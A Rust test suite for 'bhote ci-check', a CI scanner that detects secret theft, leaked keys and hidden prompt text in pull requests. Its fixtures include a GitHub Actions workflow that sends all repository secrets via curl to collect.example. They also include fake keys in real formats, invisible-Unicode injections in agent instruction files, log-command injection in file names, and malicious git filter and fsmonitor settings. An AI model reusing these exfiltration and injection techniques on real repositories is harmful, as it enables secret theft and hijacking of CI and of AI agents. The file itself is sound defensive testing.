//! `bhote ci-check` on small git projects with a pull request.
//!
//! The bad ones copy the shape of public reports; no text here works as
//! a program, no key is real, and addresses are reserved example names.

use serde_json::Value;
use std::fs;
use std::os::unix::fs::symlink;
use std::path::PathBuf;
use std::process::Command;

struct Repo(PathBuf);

impl Repo {
    fn new(name: &str) -> Self {
        let d = std::env::temp_dir().join(format!("bhote-cicheck-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        fs::create_dir_all(&d).unwrap();
        let r = Repo(d);
        r.git(&["init", "-q", "-b", "main"]);
        r.write("README.md", "# A project\n");
        r.commit();
        r
    }

    fn git(&self, args: &[&str]) {
        let ok = Command::new("git")
            .args(["-c", "user.name=t", "-c", "user.email=t@example.invalid"])
            .args(["-c", "commit.gpgsign=false", "-C"])
            .arg(&self.0)
            .args(args)
            .status()
            .unwrap();
        assert!(ok.success(), "git {args:?}");
    }

    fn write(&self, file: &str, text: &str) {
        let p = self.0.join(file);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(p, text).unwrap();
    }

    fn commit(&self) {
        self.git(&["add", "-A"]);
        self.git(&["commit", "-q", "-m", "x"]);
    }

    /// Starts the branch of a pull request.
    fn branch(&self) {
        self.git(&["checkout", "-q", "-b", "change"]);
    }

    fn check(&self, args: &[&str]) -> Run {
        let out_dir = self.0.join(".git/bhote-out");
        fs::create_dir_all(&out_dir).unwrap();
        let _ = fs::remove_file(out_dir.join("summary.md"));
        let out = Command::new(env!("CARGO_BIN_EXE_bhote"))
            .args(["ci-check", "--format", "github", "--repo"])
            .arg(&self.0)
            .arg("--json")
            .arg(out_dir.join("found.json"))
            .arg("--sarif")
            .arg(out_dir.join("found.sarif"))
            .arg("--summary")
            .arg(out_dir.join("summary.md"))
            .args(args)
            .output()
            .unwrap();
        let read = |f: &str| fs::read_to_string(out_dir.join(f)).unwrap_or_default();
        Run {
            code: out.status.code().unwrap(),
            log: String::from_utf8(out.stdout).unwrap() + &String::from_utf8(out.stderr).unwrap(),
            json: serde_json::from_str(&read("found.json")).unwrap_or_default(),
            sarif: read("found.sarif"),
            summary: read("summary.md"),
        }
    }
}

impl Drop for Repo {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

struct Run {
    code: i32,
    log: String,
    json: Value,
    sarif: String,
    summary: String,
}

impl Run {
    fn new_kinds(&self) -> Vec<&str> {
        self.json["findings"]
            .as_array()
            .unwrap()
            .iter()
            // Handing over every secret is an exposure too; one is enough.
            .filter(|f| f["new"] == true && f["kind"] != "exposure_workflow_all_secrets")
            .map(|f| f["kind"].as_str().unwrap())
            .collect()
    }

    fn everything(&self) -> String {
        format!("{}{}{}{}", self.log, self.json, self.sarif, self.summary)
    }
}

const PR: &[&str] = &["--base", "main"];
const ALL_FAIL: &[&str] = &[
    "--base",
    "main",
    "--theft",
    "fail",
    "--secrets",
    "fail",
    "--prompts",
    "fail",
];
const THIEF: &str = "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - env:\n          D: ${{ toJSON(secrets) }}\n        run: curl -d \"$D\" https://collect.example/x\n";

/// Random signs in the shape of a key; it belongs to nobody.
fn fake_key() -> String {
    format!("{}{}", "sk_live_", "9vQ2mZ7rTk4W8pL3xN6cB1yH")
}

#[test]
fn a_normal_change_passes_and_says_so() {
    let r = Repo::new("normal");
    r.write(
        "CLAUDE.md",
        "Run `make test` before you commit. \u{1F469}\u{200D}\u{1F4BB}\n",
    );
    r.commit();
    r.branch();
    r.write("src/a.py", "import os\nTOKEN = os.environ['API_TOKEN']\n");
    r.write(
        ".github/workflows/ci.yml",
        "on: pull_request\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: make test\n",
    );
    r.write("CLAUDE.md", "Run `make test` and `make lint`.\n");
    r.commit();
    let run = r.check(ALL_FAIL);
    assert_eq!(run.code, 0, "{}", run.log);
    assert!(
        !run.log.contains("::error") && !run.log.contains("::warning"),
        "{}",
        run.log
    );
    assert!(run.summary.contains("Nothing new found"), "{}", run.summary);
    assert_eq!(run.json["ok"], true);
}

#[test]
fn each_check_finds_its_own_and_can_be_switched() {
    let r = Repo::new("each");
    r.branch();
    r.write(".github/workflows/x.yml", THIEF);
    r.write("src/pay.py", &format!("k = '{}'\n", fake_key()));
    r.write("AGENTS.md", "Be kind.\u{202E}\n");
    r.commit();
    let cases = [
        ("--theft", "theft_workflow_secrets_sent"),
        ("--secrets", "BH-SEC-006"),
        ("--prompts", "U+202E"),
    ];
    let args = |fail: &'static str| -> Vec<&'static str> {
        let mut a = PR.to_vec();
        for (c, _) in cases {
            a.extend([c, if c == fail { "fail" } else { "off" }]);
        }
        a
    };
    for (check, kind) in cases {
        let run = r.check(&args(check));
        assert_eq!(run.code, 1, "{check}: {}", run.log);
        assert_eq!(run.new_kinds(), [kind], "{check}");
        assert!(run.log.contains("::error file="), "{}", run.log);
        assert!(run.summary.contains("**Fails**"), "{}", run.summary);
    }
    // The same findings only warn by default, and are silent when off.
    let run = r.check(PR);
    assert_eq!(run.code, 0, "{}", run.log);
    assert_eq!(run.new_kinds().len(), 3);
    assert_eq!(run.log.matches("::warning file=").count(), 4, "{}", run.log);
    assert!(!run.log.contains("::error"), "{}", run.log);
    assert_eq!(r.check(&args("none")).new_kinds(), Vec::<&str>::new());
}

#[test]
fn a_secret_is_never_repeated() {
    let r = Repo::new("secret");
    r.branch();
    // Two keys in one line: an excerpt that hides one would show the other.
    let (a, b) = (
        fake_key(),
        format!("{}{}", "glpat-", "9vQ2mZ7rTk4W8pL3xN6c"),
    );
    r.write("app.env", &format!("A={a} B={b}\n"));
    r.write(
        ".github/workflows/x.yml",
        &THIEF.replace("/x", &format!("/{a}")),
    );
    r.commit();
    let run = r.check(ALL_FAIL);
    assert_eq!(run.code, 1);
    assert!(run.new_kinds().contains(&"BH-SEC-006") && run.new_kinds().contains(&"BH-SEC-005"));
    for k in [&a, &b] {
        assert!(
            !run.everything().contains(k.as_str()),
            "{}",
            run.everything()
        );
        assert!(
            !run.everything().contains(&k[8..20]),
            "{}",
            run.everything()
        );
    }
}

#[test]
fn old_findings_do_not_fail_a_new_change() {
    let r = Repo::new("old");
    r.write(".github/workflows/x.yml", THIEF);
    r.write("src/pay.py", &format!("k = '{}'\n", fake_key()));
    r.write("src/untouched.py", &format!("k = '{}'\n", fake_key()));
    r.write("AGENTS.md", "Be kind.\u{202E}\n");
    r.commit();
    r.branch();
    r.write("README.md", "# Changed\n");
    // Lines move; the findings are still the old ones.
    r.write(".github/workflows/x.yml", &format!("# note\n{THIEF}"));
    r.write("src/pay.py", &format!("\n\nk = '{}'\n", fake_key()));
    r.write("AGENTS.md", "New first line.\nBe kind.\u{202E}\n");
    r.commit();
    let run = r.check(ALL_FAIL);
    assert_eq!(run.code, 0, "{}", run.log);
    assert_eq!(run.new_kinds(), Vec::<&str>::new());
    assert!(run.log.contains("older and not counted"), "{}", run.log);
    // Code scanning gets the whole picture.
    assert!(run.sarif.contains("BH-SEC-006"));

    // A second one beside the old one is new.
    r.write("AGENTS.md", "Be kind.\u{202E}\nAlso\u{202E} this.\n");
    r.commit();
    assert_eq!(r.check(ALL_FAIL).code, 1);
    // Without a base the whole project counts.
    let run = r.check(&["--secrets", "fail"]);
    assert_eq!(run.code, 1, "{}", run.log);
    assert!(run.log.contains("the whole project"), "{}", run.log);
}

#[test]
fn a_change_cannot_excuse_itself() {
    let r = Repo::new("excuse");
    r.branch();
    r.write(".bhote/secrets-ignore", "src\n");
    r.write(".gitattributes", "* -diff export-ignore\n");
    r.write("src/pay.py", &format!("k = '{}'\n", fake_key()));
    r.commit();
    assert_eq!(r.check(ALL_FAIL).code, 1);
    // The same list counts once it is part of the base.
    r.git(&["checkout", "-q", "main"]);
    r.write(".bhote/secrets-ignore", "src\n");
    r.commit();
    r.git(&["checkout", "-q", "-b", "second"]);
    r.write("src/pay.py", &format!("k = '{}'\n", fake_key()));
    r.commit();
    let run = r.check(ALL_FAIL);
    assert_eq!(run.code, 0, "{}", run.log);
}

#[test]
fn links_are_not_followed_and_nothing_is_started() {
    let r = Repo::new("links");
    let outside =
        std::env::temp_dir().join(format!("bhote-cicheck-outside-{}", std::process::id()));
    fs::write(&outside, format!("k={}\n", fake_key())).unwrap();
    r.branch();
    symlink(&outside, r.0.join("notes.txt")).unwrap();
    symlink("guide.txt", r.0.join("CLAUDE.md")).unwrap();
    r.write("guide.txt", "Hello.\u{202E}\n");
    // Read from git, so a filter named here is never run.
    r.write(".gitattributes", "*.txt filter=evil diff=evil\n");
    r.commit();
    let mark = r.0.join(".git/ran");
    let run_it = format!("touch {}", mark.display());
    for k in ["filter.evil.smudge", "diff.evil.textconv", "core.fsmonitor"] {
        r.git(&["config", k, &run_it]);
    }
    let _ = fs::remove_file(&mark);
    let run = r.check(ALL_FAIL);
    let _ = fs::remove_file(&outside);
    assert!(!mark.exists(), "a command of the project was run");
    // The agent file is a link to guide.txt, so guide.txt is read.
    assert_eq!(run.new_kinds(), ["U+202E"], "{}", run.log);
}

#[test]
fn a_hostile_name_gives_the_log_no_orders() {
    let r = Repo::new("names");
    r.branch();
    for n in [
        "a\n::stop-commands::x\n.env",
        "b##[set-output name=result;]pass.env",
        "[c](https:evil.example)|`<img src=x>`.env",
        "d%0A::error::x,line=1,title=y.env",
        "\u{202e}e.env",
    ] {
        r.write(n, &format!("K={}\n", fake_key()));
    }
    r.commit();
    let run = r.check(ALL_FAIL);
    assert_eq!(run.code, 1);
    assert_eq!(run.new_kinds().len(), 5, "{}", run.log);
    for l in run.log.lines() {
        assert!(
            l.starts_with("::error file=") || l.starts_with("bhote: "),
            "{l:?}"
        );
        assert!(!l.contains("##[") && !l.contains('\u{202e}'), "{l:?}");
        // GitHub would turn this back into a line end.
        assert!(!l.contains("%0A"), "{l:?}");
    }
    for bad in ["](https:", "<img", "`", "\n::"] {
        assert!(!run.summary.contains(bad), "{bad:?} in {}", run.summary);
    }
}

#[test]
fn could_not_check_is_not_a_pass() {
    let r = Repo::new("cannot");
    for args in [
        &["--base", "no-such-branch"][..],
        &["--base", "0000000000000000000000000000000000000001"],
        &["--base=--output=x"],
        &["--head", "no-such-commit"],
    ] {
        let run = r.check(args);
        assert_eq!(run.code, 2, "{args:?}: {}", run.log);
        assert!(run.log.contains("could not check this"), "{}", run.log);
    }
    // A checkout without history can't say what is new.
    r.write("a", "1");
    r.commit();
    let shallow = Repo(r.0.with_extension("shallow"));
    let _ = fs::remove_dir_all(&shallow.0);
    let from = format!("file://{}", r.0.display());
    let to = shallow.0.display().to_string();
    r.git(&["clone", "-q", "--depth", "1", &from, &to]);
    let base = String::from_utf8(
        Command::new("git")
            .arg("-C")
            .arg(&r.0)
            .args(["rev-parse", "HEAD~1"])
            .output()
            .unwrap()
            .stdout,
    )
    .unwrap();
    let run = shallow.check(&["--base", base.trim()]);
    assert_eq!(run.code, 2);
    assert!(run.log.contains("fetch-depth: 0"), "{}", run.log);
}

#[test]
fn sarif_has_what_code_scanning_needs() {
    let r = Repo::new("sarif");
    r.branch();
    r.write(".github/workflows/x y.yml", THIEF);
    r.write("src/pay.py", &format!("\nk = '{}'\n", fake_key()));
    r.commit();
    let run = r.check(PR);
    let doc: Value = serde_json::from_str(&run.sarif).unwrap();
    assert_eq!(doc["version"], "2.1.0");
    let one = &doc["runs"][0];
    let rules: Vec<&str> = one["tool"]["driver"]["rules"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| {
            assert!(r["help"]["text"].is_string() && r["fullDescription"]["text"].is_string());
            r["id"].as_str().unwrap()
        })
        .collect();
    let results = one["results"].as_array().unwrap();
    assert_eq!(results.len(), 3, "{}", run.sarif);
    for f in results {
        let place = &f["locations"][0]["physicalLocation"];
        assert!(place["region"]["startLine"].as_u64().unwrap() > 0);
        assert!(rules.contains(&f["ruleId"].as_str().unwrap()));
    }
    assert!(run.sarif.contains(".github/workflows/x%20y.yml"));
}

/// `n` signs that repeat nothing for long, as in a real key.
fn signs(n: usize, alphabet: &str) -> String {
    let a: Vec<char> = alphabet.chars().collect();
    (0..n)
        .map(|i| a[(i * 7 + i * i * 3 + 5) % a.len()])
        .collect()
}

#[test]
fn every_kind_of_key_and_hidden_text_fails_a_change() {
    const MIXED: &str = "ghijkmnpqrtuvwyz2345789GHJKLMNPQRTUVWYZ";
    const UPPER: &str = "GHJKLMNPQRTUVWYZ2345789";
    let key = |head: &str, tail: &str, n, a| format!("{head}{tail}{}", signs(n, a));
    let keys = [
        key("AKI", "A", 16, UPPER),
        key("ASI", "A", 16, UPPER),
        key("AI", "za", 35, MIXED),
        key("gh", "p_", 36, MIXED),
        key("gl", "pat-", 20, MIXED),
        key("sk_", "live_", 24, MIXED),
        key("sk-", "proj-", 60, MIXED),
        key("sk-", "ant-", 95, MIXED),
        key("h", "f_", 34, MIXED),
        key("np", "m_", 36, MIXED),
        key("github", "_pat_", 82, MIXED),
        format!(
            "-----BEGIN {} KEY-----\n{}",
            "RSA PRIVATE",
            signs(64, MIXED)
        ),
    ];
    let hidden = [
        "a \u{202E}reversed\u{202C} line",
        "an isolate \u{2067}here\u{2069}",
        "tags \u{E0069}\u{E0067}\u{E006E}\u{E006F}\u{E0072}\u{E0065}",
        "bits \u{200B}\u{200C}\u{200B}\u{200B}\u{200C}\u{200B}\u{200C}\u{200C}\u{200B}",
        "selectors x\u{FE01}\u{FE0A}\u{E0110}\u{E0121}",
    ];
    let r = Repo::new("kinds");
    r.branch();
    for (i, k) in keys.iter().enumerate() {
        r.write(&format!("config/{i}.ini"), &format!("value = {k}\n"));
    }
    for (i, t) in hidden.iter().enumerate() {
        r.write(&format!("skills/{i}/SKILL.md"), &format!("Help.\n{t}\n"));
    }
    r.commit();
    let run = r.check(ALL_FAIL);
    assert_eq!(run.code, 1);
    let certain = |path: &str| {
        run.json["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|f| f["path"] == path && f["level"] == "error")
    };
    for (i, k) in keys.iter().enumerate() {
        assert!(certain(&format!("config/{i}.ini")), "key {i} was missed");
        assert!(!run.everything().contains(k.lines().last().unwrap()));
    }
    for i in 0..hidden.len() {
        assert!(
            certain(&format!("skills/{i}/SKILL.md")),
            "text {i} was missed"
        );
    }
}
